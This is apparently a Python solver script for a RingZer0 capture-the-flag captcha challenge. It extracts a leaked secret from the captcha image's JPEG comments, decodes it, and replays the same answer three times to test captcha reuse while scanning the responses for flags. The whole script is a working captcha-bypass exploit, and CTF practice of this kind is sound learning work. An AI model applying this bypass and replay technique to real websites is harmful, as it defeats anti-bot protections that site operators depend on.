#!/usr/bin/env python3
from pathlib import Path
from urllib.parse import urljoin
import json
import re

import requests

from solve_captcha4 import decode_secret, jpeg_comments


BASE = "http://challenges.ringzer0ctf.com:10324/"
OUT = Path(__file__).resolve().parent / "reuse_probe"
OUT.mkdir(exist_ok=True)


def success_count(text):
    m = re.search(r"You now have\s+([0-9]+)\s+success", text)
    return int(m.group(1)) if m else None


def main():
    s = requests.Session()
    s.get(urljoin(BASE, "form4.php"), timeout=15)
    img = s.get(urljoin(BASE, "captcha/captchabroken4.php?new"), timeout=15)
    secret = [c.split(":", 1)[1].strip() for c in jpeg_comments(img.content) if c.startswith("SECRET:")][0]
    answer = decode_secret(secret)
    results = []
    for i in range(3):
        r = s.post(urljoin(BASE, "captcha4.php"), data={"captcha": answer}, timeout=15)
        (OUT / f"reuse_{i}.html").write_text(r.text, encoding="utf-8", errors="replace")
        results.append({
            "i": i,
            "status": r.status_code,
            "success": success_count(r.text),
            "need": re.findall(r"You need\s+([0-9]+)", r.text),
            "flag_like": re.findall(r"FLAG-[A-Za-z0-9_{}\\-]+", r.text),
            "excerpt": " ".join(re.sub(r"<[^>]+>", " ", r.text).split())[:400],
        })
    print(json.dumps({"secret": secret, "answer": answer, "cookies": s.cookies.get_dict(), "results": results}, indent=2, sort_keys=True))


if __name__ == "__main__":
    main()
